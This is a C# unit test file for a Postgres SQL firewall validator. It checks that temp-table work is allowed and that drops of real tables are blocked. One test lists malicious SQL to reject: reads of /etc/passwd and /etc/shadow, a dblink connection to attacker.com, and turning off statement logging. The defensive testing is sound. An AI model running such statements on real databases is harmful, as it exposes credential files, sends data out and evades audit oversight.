using DbMind.Domain.ValueObjects;
using DbMind.Infrastructure.Security.SqlFirewall;
using Xunit;

namespace DbMind.UnitTests.Security;

public sealed class PostgresFirewallValidatorTests
{
    private readonly CompositeSqlFirewallValidator _validator = new();

    [Fact]
    public void ValidatePreFlight_ShouldAllow_PostgresSessionTempTableLifecycle()
    {
        const string sql = """
            CREATE TEMP TABLE temp_slow_queries (
                query_id INT,
                duration_ms NUMERIC
            );

            INSERT INTO temp_slow_queries (query_id, duration_ms)
            SELECT id, total_time FROM public.query_stats;

            SELECT query_id, duration_ms FROM temp_slow_queries;

            DROP TABLE temp_slow_queries;
            """;

        var result = _validator.ValidatePreFlight(sql, DatabaseType.Postgres);

        Assert.True(result.IsApproved);
        Assert.Empty(result.Violations);
        Assert.Contains("temp_slow_queries", result.DetectedTempTables, StringComparer.OrdinalIgnoreCase);
    }

    [Fact]
    public void ValidatePreFlight_ShouldAllow_ExplicitPgTempSchemaDrop()
    {
        const string sql = "DROP TABLE IF EXISTS pg_temp.session_stage;";

        var result = _validator.ValidatePreFlight(sql, DatabaseType.Postgres);

        Assert.True(result.IsApproved);
        Assert.Empty(result.Violations);
    }

    [Fact]
    public void ValidatePreFlight_ShouldBlock_DropOnPhysicalPostgresTable()
    {
        const string sql = "DROP TABLE public.customers;";

        var result = _validator.ValidatePreFlight(sql, DatabaseType.Postgres);

        Assert.False(result.IsApproved);
        Assert.Contains(result.Violations, v => v.Code == "DROP_PHYSICAL_TABLE_FORBIDDEN");
    }

    [Fact]
    public void ValidatePreFlight_ShouldBlock_MultiObjectDropWithTempAndPhysicalTable()
    {
        const string sql = """
            CREATE TEMPORARY TABLE tmp_session (id INT);
            DROP TABLE tmp_session, public.orders;
            """;

        var result = _validator.ValidatePreFlight(sql, DatabaseType.Postgres);

        Assert.False(result.IsApproved);
        Assert.Contains(result.Violations, v => v.Code == "DROP_PHYSICAL_TABLE_FORBIDDEN");
    }

    [Theory]
    [InlineData("SELECT pg_read_file('/etc/passwd');", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT pg_ls_dir('/var/lib/postgresql/data');", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT lo_import('/etc/shadow');", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT * FROM dblink('host=attacker.com user=postgres', 'SELECT 1') AS t(id int);", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT pg_sleep(30);", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT pg_terminate_backend(1234);", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    [InlineData("SELECT set_config('log_statement', 'none', false);", "DANGEROUS_SYSTEM_FUNCTION_FORBIDDEN")]
    public void ValidatePreFlight_ShouldBlock_DangerousPostgresSystemFunctions(
        string maliciousSql,
        string expectedViolationCode)
    {
        var result = _validator.ValidatePreFlight(maliciousSql, DatabaseType.Postgres);

        Assert.False(result.IsApproved);
        Assert.Contains(result.Violations, v => v.Code == expectedViolationCode);
    }
}
